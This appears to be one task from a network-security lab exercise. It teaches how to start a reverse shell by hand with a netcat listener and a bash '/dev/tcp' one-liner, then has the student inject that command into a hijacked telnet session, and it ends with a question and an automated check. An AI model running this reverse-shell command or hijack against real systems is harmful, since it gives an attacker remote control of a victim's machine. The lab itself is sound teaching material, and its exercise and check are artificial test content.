An attacker who can inject one command wants to run many. The usual way is to set up a back door: a reverse shell, a shell on the victim that connects back to the attacker.

First, start a reverse shell by hand, to see how one works:

1. On the attacker (`10.9.0.1`), in the `seed@VM` tab, listen with netcat:

   ```
   $ nc -lnv 9090
   Listening on 0.0.0.0 9090
   ```

2. On the victim (`10.9.0.5`), in the `victim` tab, run:

   ```
   $ /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
   ```

   - `/bin/bash -i`: an interactive shell, with a prompt
   - `> /dev/tcp/10.9.0.1/9090`: its output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`
   - `0<&1`: its input (file descriptor 0) comes from the same connection
   - `2>&1`: so do its errors (file descriptor 2)

3. Netcat prints `Connection received on 10.9.0.5 ...`, and its prompt is now a shell on the victim.

For the attack itself, you have no access to the victim. Inject the reverse-shell command into a telnet session between `user1` and the victim with session hijacking, as in Task 3, and get a reverse shell on the victim. Keep `nc` listening in `seed@VM`, and use `seed@VM (2)` from the `+` tab for `tcpdump` and your program.

> **Questions:** Which user does your reverse shell run as on the victim, and why that one?

> **Check:** the Check looks on the victim for a shell connected to port 9090 on your machine, `10.9.0.1`. It passes while that connection is open, so keep `nc` and the shell running while you press it.
